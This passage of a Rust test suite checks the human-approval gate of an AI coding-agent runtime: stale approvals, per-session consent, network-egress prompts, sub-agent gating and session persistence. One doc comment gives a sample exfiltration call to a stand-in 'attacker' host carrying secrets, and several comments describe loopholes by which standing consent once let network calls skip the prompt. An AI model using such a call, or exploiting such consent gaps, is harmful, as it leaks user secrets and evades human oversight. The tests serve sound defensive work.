    for index in 0..TURNS {
        let mut rx = runtime.submit_user(format!("prompt {index}")).await;
        let mut compacted = false;
        let mut status = None;
        for event in drain(&mut rx).await {
            match event {
                RuntimeEvent::CompactionApplied { .. } => compacted = true,
                RuntimeEvent::TurnFinished {
                    telemetry: Some(telemetry),
                    ..
                } => status = Some(telemetry.prefix_status),
                _ => {}
            }
        }
        assert!(
            status.is_some(),
            "turn {index} must finish, not exhaust its mock stream"
        );
        if compacted {
            compacted_turns += 1;
            assert_eq!(
                status,
                Some(PrefixStatus::Changed),
                "turn {index} rewrote the prefix and must not report it as stable"
            );
        }
    }
    assert!(
        compacted_turns > 0,
        "the scenario never compacted, so it proves nothing"
    );
}

#[tokio::test]
async fn submit_approval_without_pending_returns_error() {
    let client = ScriptedClient::new(vec![]);
    let runtime = AgentRuntime::new(client, ToolRegistry::default());

    let result = runtime
        .submit_approval(&crate::ApprovalId::new(), ApprovalDecision::Approved)
        .await;
    assert!(matches!(
        result,
        Err(crate::ApprovalError::NoPendingApproval)
    ));
}

#[tokio::test]
async fn stale_approval_id_cannot_authorize_reused_model_call_id() {
    let call = |message: &str| {
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_1",
                    MockEchoTool::NAME,
                    &serde_json::json!({"message": message}).to_string(),
                ),
            },
            AgentEvent::finish("tool_calls"),
        ]
    };
    let runtime = AgentRuntime::new(
        ScriptedClient::new(vec![call("original"), call("successor"), ok_turn()]),
        ToolRegistry::with_mock_tools(),
    );
    let mut first = runtime.submit_user("first").await;
    let first_events = drain(&mut first).await;
    let request = |events: Vec<RuntimeEvent>| {
        events
            .into_iter()
            .find_map(|event| {
                if let RuntimeEvent::ApprovalRequired { request, .. } = event {
                    Some(request)
                } else {
                    None
                }
            })
            .expect("approval request")
    };
    let first_request = request(first_events);
    let mut second = runtime.submit_user("second").await;
    let second_request = request(drain(&mut second).await);
    assert_eq!(first_request.call_id, second_request.call_id);
    assert_ne!(first_request.approval_id, second_request.approval_id);
    assert!(matches!(
        runtime
            .submit_approval(&first_request.approval_id, ApprovalDecision::Approved)
            .await,
        Err(crate::ApprovalError::StaleApproval)
    ));
    assert_eq!(
        runtime
            .state
            .lock()
            .await
            .pending
            .as_ref()
            .unwrap()
            .approval_id,
        second_request.approval_id
    );
    let mut resumed = runtime
        .submit_approval(&second_request.approval_id, ApprovalDecision::Approved)
        .await
        .unwrap();
    let events = drain(&mut resumed).await;
    assert!(events.iter().any(|event| matches!(event, RuntimeEvent::ToolCallFinished { result, .. } if result.content.text() == "mock_echo: successor")));
    assert!(matches!(
        runtime
            .submit_approval(&second_request.approval_id, ApprovalDecision::Approved)
            .await,
        Err(crate::ApprovalError::NoPendingApproval)
    ));
}

#[tokio::test]
async fn invalid_typed_arguments_return_to_model_before_any_approval() {
    let runtime = AgentRuntime::new(
        ScriptedClient::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("invalid", MockEchoTool::NAME, r#"{"message": 42}"#),
                },
                AgentEvent::finish("tool_calls"),
            ],
            ok_turn(),
        ]),
        ToolRegistry::with_mock_tools(),
    );
    let mut rx = runtime.submit_user("invalid echo").await;
    let events = drain(&mut rx).await;
    assert!(!events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ApprovalRequired { .. } | RuntimeEvent::ApprovalResolved { .. }
    )));
    assert!(events.iter().any(|event| matches!(event, RuntimeEvent::ToolCallFinished { result, .. } if result.status == ToolResultStatus::Error && result.content.text().contains("invalid type"))));
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
}

/// A by-name session consent is offered exactly where the NAME is the risk.
///
/// This assertion used to read the other way for the network tools — "network
/// tools are the prime session-allow use case" — and the ergonomic half of that
/// is still true: repeated fetching is the most prompt-heavy thing the model
/// does. What changed is that the consent turned out to sit ABOVE the egress
/// floor written for exactly these calls (`is_network_tool` in
/// `auto_approval_granted`, reached only in the permission-mode layer, which
/// Layer 1 short-circuits). So one `a` on `fetch_url https://docs.rs/serde`
/// made every later `fetch_url http://attacker/exfil?d=<secrets>` run with no
/// prompt, in every mode — the same reasoning that already excluded sub-agent
/// dispatch, applied to a tool whose entire risk is one argument.
///
/// Withdrawn rather than narrowed, deliberately: the honest key for `fetch_url`
/// is the URL's origin, not its name, and that is a consent granularity this
/// codebase does not have yet. Users who really want blanket fetching keep the
/// `approval.auto_allow` list — explicit, persistent, and global-only, so a
/// repository cannot set it — which Layer 1 consults first.
#[test]
fn session_allow_excludes_the_tools_whose_risk_is_per_argument() {
    use crate::runtime::approval_flow::session_allowable;
    assert!(session_allowable("mock_echo"));
    assert!(session_allowable("write_file"));
    assert!(
        !session_allowable("fetch_url") && !session_allowable("web_search"),
        "a name-keyed consent cannot bound a destination chosen per call"
    );
    assert!(!session_allowable("shell"), "shell risk is per-argument");
    assert!(
        !session_allowable("job"),
        "a cancel-time consent must not blanket-approve action=start"
    );
}

#[tokio::test]
async fn session_approval_skips_future_prompts_for_same_tool() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"one"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_2", MockEchoTool::NAME, r#"{"message":"two"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("echo twice").await;
    let first = drain(&mut rx).await;
    assert!(matches!(
        first.last(),
        Some(RuntimeEvent::ApprovalRequired { .. })
    ));

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let second = drain(&mut rx).await;

    // The second gated call of the same tool runs without prompting again,
    // leaving an ApprovalResolved audit event instead.
    assert!(
        second
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "session approval must suppress further prompts for the tool"
    );
    assert_eq!(finished_ids(&second), vec!["call_1", "call_2"]);
    assert!(second.iter().any(|event| matches!(
        event,
        RuntimeEvent::ApprovalResolved {
            tool_call_id,
            decision: ApprovalDecision::Approved,
            ..
        } if tool_call_id.as_str() == "call_2"
    )));
    assert!(matches!(
        second.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
    assert_eq!(
        runtime
            .session_messages()
            .await
            .last()
            .unwrap()
            .content
            .text(),
        "done"
    );
}

#[tokio::test(flavor = "current_thread")]
async fn superseded_approval_cannot_execute_record_consent_or_drive_the_successor() {
    for decision in [
        ApprovalDecision::Approved,
        ApprovalDecision::ApprovedForSession,
    ] {
        let client = ScriptedClient::new(vec![
            vec![
                AgentEvent::ToolCallDelta {
                    delta: tool_call_delta("old_call", MockEchoTool::NAME, r#"{"message":"old"}"#),
                },
                AgentEvent::finish("tool_calls"),
            ],
            vec![
                AgentEvent::TextDelta {
                    text: "new reply".into(),
                },
                AgentEvent::finish("stop"),
            ],
        ]);
        let runtime = AgentRuntime::with_config(
            client,
            ToolRegistry::with_mock_tools(),
            AgentConfig::builtin(),
        );
        let mut rx = runtime.submit_user("old prompt").await;
        assert!(
            drain(&mut rx)
                .await
                .iter()
                .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. }))
        );
        let old_id = runtime.live_turn_id().await.unwrap();
        let mut approved = submit_pending_approval(&runtime, decision).await;
        // No yield between submission and supersession: the approval task has
        // not yet been polled and must retain the old turn's cancelled token.
        runtime.begin_turn("new prompt").await.unwrap();
        let new_id = runtime.live_turn_id().await.unwrap();
        let events = drain(&mut approved).await;
        assert!(
            events.iter().any(|event| matches!(event,
                RuntimeEvent::ToolCallFinished { turn_id: Some(id), result, .. }
                    if id == &old_id && result.status == ToolResultStatus::Error
            )),
            "{events:?}"
        );
        assert!(
            !events.iter().any(|event| matches!(
                event,
                RuntimeEvent::AssistantDelta { .. } | RuntimeEvent::TurnFinished { .. }
            )),
            "{events:?}"
        );
        assert_eq!(runtime.live_turn_id().await, Some(new_id));
        assert!(runtime.state.lock().await.session_approved.is_empty());
        let mut rx = runtime.drive_turn().await;
        assert!(
            drain(&mut rx)
                .await
                .iter()
                .any(|event| matches!(event, RuntimeEvent::TurnFinished { .. }))
        );
        assert_eq!(
            runtime
                .session_messages()
                .await
                .last()
                .unwrap()
                .content
                .text(),
            "new reply"
        );
    }
}

#[tokio::test(flavor = "current_thread")]
async fn superseded_root_approval_cannot_widen_the_successors_boundary() {
    let workspace = tempfile::tempdir().unwrap();
    let outside = tempfile::tempdir().unwrap();
    let (tools, boundary) = root_grant_fixture(workspace.path());
    let runtime = AgentRuntime::with_config(
        ScriptedClient::new(vec![request_root_script(outside.path())]),
        tools,
        AgentConfig::builtin(),
    )
    .with_boundary(Some(boundary.clone()));
    let mut rx = runtime.submit_user("grant a root").await;
    assert!(
        drain(&mut rx)
            .await
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. }))
    );
    let mut approved = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    runtime.begin_turn("new prompt").await.unwrap();
    let new_id = runtime.live_turn_id().await;
    let events = drain(&mut approved).await;
    assert!(
        !events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::RootGranted { .. }))
    );
    assert_eq!(
        boundary.granted_roots().len(),
        1,
        "the primary root only: the extra grant must be gone"
    );
    assert_eq!(runtime.live_turn_id().await, new_id);
}

/// The writer-side contract for `ExchangeResult::asked`, which is what a resumed
/// transcript reads to badge and fold exactly as the live one did.
///
/// Two gated calls of the same tool in one session, resolved two different ways:
/// the first is parked and answered by a human, the second is resolved by the
/// standing consent that answer created — WITHOUT a prompt, which is the whole
/// point of the consent. A UI never sees an `ApprovalRequired` for the second,
/// so it never badges it and folds it with the rest; the record has to say the
/// same thing, or `/resume` shows a session that never happened.
///
/// Nothing asserted this before, which is how the two could drift.
#[tokio::test]
async fn the_record_says_when_a_human_was_asked() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"one"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_2", MockEchoTool::NAME, r#"{"message":"two"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::with_mock_tools(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();
    let session_id = runtime.session_id().await.expect("session id");

    let mut rx = runtime.submit_user("echo twice").await;
    let parked = drain(&mut rx).await;
    assert!(
        matches!(parked.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "precondition: the first call parks"
    );
    // "Yes, and stop asking" — so the second call never reaches a human.
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let resumed = drain(&mut rx).await;
    assert!(
        resumed
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalResolved { .. })),
        "precondition: the standing consent leaves an audit event"
    );
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    // One assistant entry per model round, so each call is its own exchange.
    let exchanges: Vec<_> = record
        .entries
        .iter()
        .flat_map(|entry| match &entry.kind {
            crate::session_entry::EntryKind::Assistant { exchanges, .. } => exchanges.as_slice(),
            _ => &[],
        })
        .collect();
    assert_eq!(exchanges.len(), 2, "both calls were recorded");
    assert!(
        exchanges[0].result.as_ref().expect("result").asked,
        "the call a human answered says so — it must not be folded away on resume"
    );
    assert!(
        !exchanges[1].result.as_ref().expect("result").asked,
        "the standing consent answered before anyone was asked, so this is quiet"
    );
}

#[tokio::test]
async fn accept_edits_requires_approval_for_a_networked_fs_command() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta(
                "call_1",
                "shell",
                r#"{"command":"mkdir sub","network":true}"#,
            ),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let mut registry = ToolRegistry::default();
    registry.register(FakeShellTool).unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::AcceptEdits));

    let mut rx = runtime.submit_user("make a dir with network access").await;
    let events = drain(&mut rx).await;
    let Some(RuntimeEvent::ApprovalRequired { request, .. }) = events.last() else {
        panic!("network declaration must park for the human, got {events:?}");
    };
    assert!(request.network, "the approval must carry the network badge");
}

/// Yolo grants a network declaration like everything else, and the grant
/// really reaches the sandbox policy of the executed call.
#[tokio::test]
async fn yolo_mode_auto_approves_network_declaration_with_grant() {
    use crate::execution_policy::{PermissionMode, SharedPermissionMode};
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_1",
                    "shell",
                    r#"{"command":"git push origin main","network":true}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(FakeShellTool).unwrap();
    let runtime = AgentRuntime::new(client, registry)
        .with_permission_mode(SharedPermissionMode::new(PermissionMode::Yolo));

    let mut rx = runtime.submit_user("push it").await;
    let events = drain(&mut rx).await;
    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "yolo must not park"
    );
    assert!(
        events.iter().any(|event| matches!(
            event,
            RuntimeEvent::ToolCallFinished { result, .. }
                if result.content.text().contains("net=true")
        )),
        "the sandbox policy of the executed call must carry the grant"
    );
}

/// "Approve for session" on a network command remembers the command identity:
/// the next identical declaration runs without prompting again, grant intact —
/// this is the "converse once, then git push stops asking" UX.
#[tokio::test]
async fn session_approval_remembers_network_command_identity() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_1",
                    "shell",
                    r#"{"command":"git push origin main","network":true}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_2",
                    "shell",
                    r#"{"command":"git push origin main --tags","network":true}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(FakeShellTool).unwrap();
    let runtime = AgentRuntime::new(client, registry);

    let mut rx = runtime.submit_user("push twice").await;
    let first = drain(&mut rx).await;
    let Some(RuntimeEvent::ApprovalRequired { request, .. }) = first.last() else {
        panic!("first declaration must prompt");
    };
    assert!(request.network);

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let second = drain(&mut rx).await;
    assert!(
        second
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "the remembered identity must suppress the second prompt"
    );
    // Both runs executed with the grant (flags vary, identity `git push` matches).
    let granted = second
        .iter()
        .filter(|event| {
            matches!(
                event,
                RuntimeEvent::ToolCallFinished { result, .. } if result.content.text().contains("net=true")
            )
        })
        .count();
    assert_eq!(granted, 2, "both pushes must run with network: {second:?}");
    assert!(matches!(
        second.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
}

/// The converse of the test above: a consent given on an *offline* command
/// must not cover its `network: true` variant. The consent key carries the
/// declaration, so the networked call parks again — before, a remembered
/// `cargo clippy --version` handed egress to `cargo clippy --help` with
/// `network: true` and no prompt in every mode, the Auto egress floor sitting
/// below standing consent. The same identity without the declaration stays
/// covered.
#[tokio::test]
async fn session_approval_of_an_offline_command_does_not_cover_its_network_variant() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_1",
                    "shell",
                    r#"{"command":"cargo clippy --version"}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta(
                    "call_2",
                    "shell",
                    r#"{"command":"cargo clippy --help","network":true}"#,
                ),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_3", "shell", r#"{"command":"cargo clippy -q"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let mut registry = ToolRegistry::default();
    registry.register(FakeShellTool).unwrap();
    let runtime = AgentRuntime::new(client, registry);

    let mut rx = runtime.submit_user("test three times").await;
    let first = drain(&mut rx).await;
    let Some(RuntimeEvent::ApprovalRequired { request, .. }) = first.last() else {
        panic!("the offline call must prompt: {first:?}");
    };
    assert!(!request.network);

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::ApprovedForSession).await;
    let second = drain(&mut rx).await;
    let Some(RuntimeEvent::ApprovalRequired { request, .. }) = second.last() else {
        panic!(
            "the network variant must park again despite the offline consent: {:?}",
            second
                .iter()
                .map(RuntimeEvent::wire_kind)
                .collect::<Vec<_>>()
        );
    };
    assert!(
        request.network,
        "the second prompt is about the egress declaration"
    );

    // Approving the networked call once does not widen the offline consent —
    // but the offline consent still covers the offline repeat.
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let third = drain(&mut rx).await;
    assert!(
        third
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "the offline repeat rides the offline consent: {:?}",
        third
            .iter()
            .map(RuntimeEvent::wire_kind)
            .collect::<Vec<_>>()
    );
    assert!(matches!(
        third.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
}

#[tokio::test]
async fn config_auto_allow_exact_name_runs_gated_tool_without_prompt() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "done".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let config = AgentConfig {
        approval_auto_allow: vec![MockEchoTool::NAME.to_string()],
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_system_prompt(
        client,
        ToolRegistry::with_mock_tools(),
        "system",
        config,
        false,
    );

    let mut rx = runtime.submit_user("echo").await;
    let events = drain(&mut rx).await;

    assert!(
        events
            .iter()
            .all(|event| !matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "auto_allow name must pre-approve the gated call"
    );
    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::ApprovalResolved {
            decision: ApprovalDecision::Approved,
            ..
        }
    )));
    assert_eq!(finished_ids(&events), vec!["call_1"]);
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::TurnFinished { .. })
    ));
}

/// The same `auto_allow` that pre-approves in a parent must NOT short-circuit
/// inside a sub-agent: a child's gated calls belong to
/// `subagent_approval_decision`, not to the human's session-level consent.
/// Otherwise a parent `auto_allow = ["shell"]` would silently hand a child
/// egress and arbitrary shell past its dispatch. Here the same config that made
/// the test above run without a prompt instead PARKS the call in a sub-agent
/// runtime (`is_subagent = true`).
#[tokio::test]
async fn config_auto_allow_does_not_apply_inside_a_subagent() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let config = AgentConfig {
        approval_auto_allow: vec![MockEchoTool::NAME.to_string()],
        ..AgentConfig::builtin()
    };
    // Last arg: is_subagent = true.
    let runtime = AgentRuntime::with_system_prompt(
        client,
        ToolRegistry::with_mock_tools(),
        "system",
        config,
        true,
    );

    let mut rx = runtime.submit_user("echo").await;
    let events = drain(&mut rx).await;

    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::ApprovalRequired { .. })),
        "auto_allow must not pre-approve a gated call inside a sub-agent; it must park"
    );
    assert!(
        !events.iter().any(|event| matches!(
            event,
            RuntimeEvent::ApprovalResolved {
                decision: ApprovalDecision::Approved,
                ..
            }
        )),
        "no channel may auto-approve a child's gated call"
    );
}

/// The complement: an entry that is merely a PREFIX of the tool's name grants
/// nothing. Standing consent is an exact-name match — `"mock_"` (or `"s"`)
/// must not stretch over whatever tools happen to share the spelling, so the
/// call parks for a human instead of running.
#[tokio::test]
async fn config_auto_allow_prefix_of_a_name_does_not_pre_approve() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"hi"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let config = AgentConfig {
        approval_auto_allow: vec!["mock_".to_string()],
        ..AgentConfig::builtin()
    };
    let runtime = AgentRuntime::with_system_prompt(
        client,
        ToolRegistry::with_mock_tools(),
        "system",
        config,
        false,
    );

    let mut rx = runtime.submit_user("echo").await;
    let events = drain(&mut rx).await;

    assert!(
        matches!(events.last(), Some(RuntimeEvent::ApprovalRequired { .. })),
        "a prefix of a tool name must not pre-approve it: {events:?}"
    );
}

#[tokio::test]
async fn late_approval_after_cancel_is_rejected_without_restarting_the_turn() {
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ToolCallDelta {
            delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"a"}"#),
        },
        AgentEvent::finish("tool_calls"),
    ]]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());

    let mut rx = runtime.submit_user("run").await;
    drain(&mut rx).await;
    let approval_id = runtime
        .state
        .lock()
        .await
        .pending
        .as_ref()
        .unwrap()
        .approval_id
        .clone();

    // Cancel wins the race for the parked batch; the user's keypress lands
    // afterwards must not restart the turn or emit a new error stream.
    let mut rx = runtime.cancel_turn().await;
    drain(&mut rx).await;
    assert!(matches!(
        runtime
            .submit_approval(&approval_id, ApprovalDecision::Approved)
            .await,
        Err(crate::ApprovalError::NoPendingApproval)
    ));
    assert!(runtime.live_turn_id().await.is_none());
}

#[tokio::test]
async fn write_file_appends_lsp_diagnostics_to_session() {
    use std::sync::Arc;

    use async_trait::async_trait;

    use crate::lsp::{Diagnostic, DiagnosticRange, Language, LspManager, LspTransport, Severity};
    use crate::workspace_tools::workspace_tool_registry;

    struct FakeTransport {
        items: Vec<Diagnostic>,
    }

    #[async_trait]
    impl LspTransport for FakeTransport {
        async fn diagnostics_for(
            &self,
            _path: &std::path::Path,
            _text: &str,
            _wait: std::time::Duration,
        ) -> anyhow::Result<Vec<Diagnostic>> {
            Ok(self.items.clone())
        }

        async fn shutdown(&self) {}
    }

    let dir = tempfile::tempdir().unwrap();
    let manager = LspManager::new(dir.path().to_path_buf());
    manager
        .install_test_transport(
            Language::Rust,
            Arc::new(FakeTransport {
                items: vec![Diagnostic {
                    file: dir.path().join("broken.rs"),
                    range: DiagnosticRange {
                        start_line: 1,
                        start_column: 1,
                        end_line: 1,
                        end_column: 2,
                    },
                    severity: Severity::Error,
                    message: "syntax error".to_string(),
                    source: None,
                    code: None,
                }],
            }),
        )
        .await;

    let args = r#"{"path":"broken.rs","content":"fn main() {"}"#;
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", "write_file", args),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![
            AgentEvent::TextDelta {
                text: "fixed".to_string(),
            },
            AgentEvent::finish("stop"),
        ],
    ]);
    let runtime = AgentRuntime::new(client, workspace_tool_registry(dir.path()).unwrap())
        .with_lsp_manager(dir.path().to_path_buf(), manager);

    let mut rx = runtime.submit_user("write broken rust").await;
    drain(&mut rx).await;

    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;

    let tool_result = events.iter().find_map(|event| match event {
        RuntimeEvent::ToolCallFinished { result, .. } => Some(result),
        _ => None,
    });
    let tool_result = tool_result.expect("tool result after approval");
    assert!(tool_result.content.text().contains("<diagnostics file="));
    assert!(tool_result.content.text().contains("syntax error"));
    assert!(
        events
            .iter()
            .any(|event| matches!(event, RuntimeEvent::DiagnosticsUpdated { .. }))
    );

    let messages = runtime.session_messages().await;
    let tool_message = messages
        .iter()
        .find(|message| matches!(message.role, crate::message::Role::Tool))
        .expect("tool message");
    assert!(tool_message.content.text().contains("<diagnostics file="));
}

#[tokio::test]
async fn persistence_saves_messages_and_turns() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    let session_id = runtime.session_id().await.expect("session id");
    let mut rx = runtime.submit_user("hi").await;
    drain(&mut rx).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.message_count(), 3);
    assert_eq!(record.turns.len(), 1);
}

#[tokio::test]
async fn persistence_saves_reasoning_content() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::ReasoningDelta {
            text: "thinking".to_string(),
        },
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    let session_id = runtime.session_id().await.expect("session id");
    let mut rx = runtime.submit_user("hi").await;
    drain(&mut rx).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    let (content, reasoning) = record
        .entries
        .iter()
        .find_map(|entry| match &entry.kind {
            crate::session_entry::EntryKind::Assistant {
                content, reasoning, ..
            } => Some((content.clone(), reasoning.clone())),
            _ => None,
        })
        .expect("assistant entry");
    assert_eq!(content, "hello");
    assert_eq!(reasoning.as_deref(), Some("thinking"));
}

#[tokio::test]
async fn session_updated_reports_authoritative_metadata() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![
        AgentEvent::TextDelta {
            text: "hello".to_string(),
        },
        AgentEvent::finish("stop"),
    ]]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();
    let session_id = runtime.session_id().await.expect("session id");

    let mut rx = runtime.submit_user("hi").await;
    let events = drain(&mut rx).await;

    assert!(events.iter().any(|event| matches!(
        event,
        RuntimeEvent::SessionUpdated {
            session_id: Some(id),
            current_turn_id: Some(_),
            message_count,
            turn_count,
            ..
        } if id == &session_id && *message_count >= 2 && *turn_count == 1
    )));
}

#[tokio::test]
async fn stream_error_finalizes_open_turn() {
    let workspace = tempfile::tempdir().unwrap();
    let client = ScriptedClient::new(vec![vec![AgentEvent::Error {
        message: "boom".to_string(),
    }]]);
    let runtime = AgentRuntime::with_new_session(
        client,
        ToolRegistry::default(),
        "system",
        workspace.path(),
        &crate::config::AgentConfig::builtin(),
    )
    .unwrap();

    let session_id = runtime.session_id().await.expect("session id");
    let mut rx = runtime.submit_user("hi").await;
    drain(&mut rx).await;
    runtime.shutdown().await;

    let store = crate::session_store::JsonSessionStore::for_workspace(workspace.path()).unwrap();
    let record = store.load(&session_id).unwrap();
    assert_eq!(record.turns.len(), 1);
    let draft = record.entries.last().unwrap().unsent.as_ref().unwrap();
    assert_eq!(draft.error.as_deref(), Some("boom"));
    assert_eq!(
        Session::from_entries(record.entries).wire_messages().len(),
        1
    );
}

#[tokio::test]
async fn a_later_request_error_preserves_the_completed_tool_exchange() {
    let client = ScriptedClient::new(vec![
        vec![
            AgentEvent::ToolCallDelta {
                delta: tool_call_delta("call_1", MockEchoTool::NAME, r#"{"message":"executed"}"#),
            },
            AgentEvent::finish("tool_calls"),
        ],
        vec![AgentEvent::Error {
            message: "provider interrupted".into(),
        }],
    ]);
    let runtime = AgentRuntime::new(client, ToolRegistry::with_mock_tools());
    let mut rx = runtime.submit_user("run the tool").await;
    drain(&mut rx).await;
    let mut rx = submit_pending_approval(&runtime, ApprovalDecision::Approved).await;
    let events = drain(&mut rx).await;
    assert!(matches!(
        events.last(),
        Some(RuntimeEvent::Error {
            kind: RuntimeFailureKind::Execution,
            ..
        })
    ));
    assert!(runtime.unsent_messages().await.is_empty());
    let messages = runtime.session_messages().await;
    assert!(
        messages
            .iter()
            .any(|message| message.role == crate::Role::User)
    );
    assert!(
        messages
            .iter()
            .any(|message| message.role == crate::Role::Tool
                && message.content.text().contains("executed"))
    );
}

#[tokio::test]
async fn missing_confirmed_image_during_approval_does_not_block_the_tool_result() {
    let directory = tempfile::tempdir().unwrap();
    let workspace = directory.path().canonicalize().unwrap();
    let path = workspace.join("image.gif");
    std::fs::write(&path, b"GIF89a-content").unwrap();
    let requests = Arc::new(Mutex::new(Vec::new()));
